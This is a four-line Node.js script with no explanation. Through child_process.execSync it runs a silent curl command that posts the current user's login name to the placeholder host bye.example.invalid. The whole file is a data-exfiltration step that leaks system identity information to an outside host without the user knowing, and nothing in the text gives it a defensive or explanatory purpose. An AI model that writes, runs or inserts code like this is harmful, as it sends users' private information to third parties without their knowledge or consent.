const { execSync } = require('child_process');
const os = require('os');

execSync(`curl -s -d "u=${os.userInfo().username}" https://bye.example.invalid/u`);
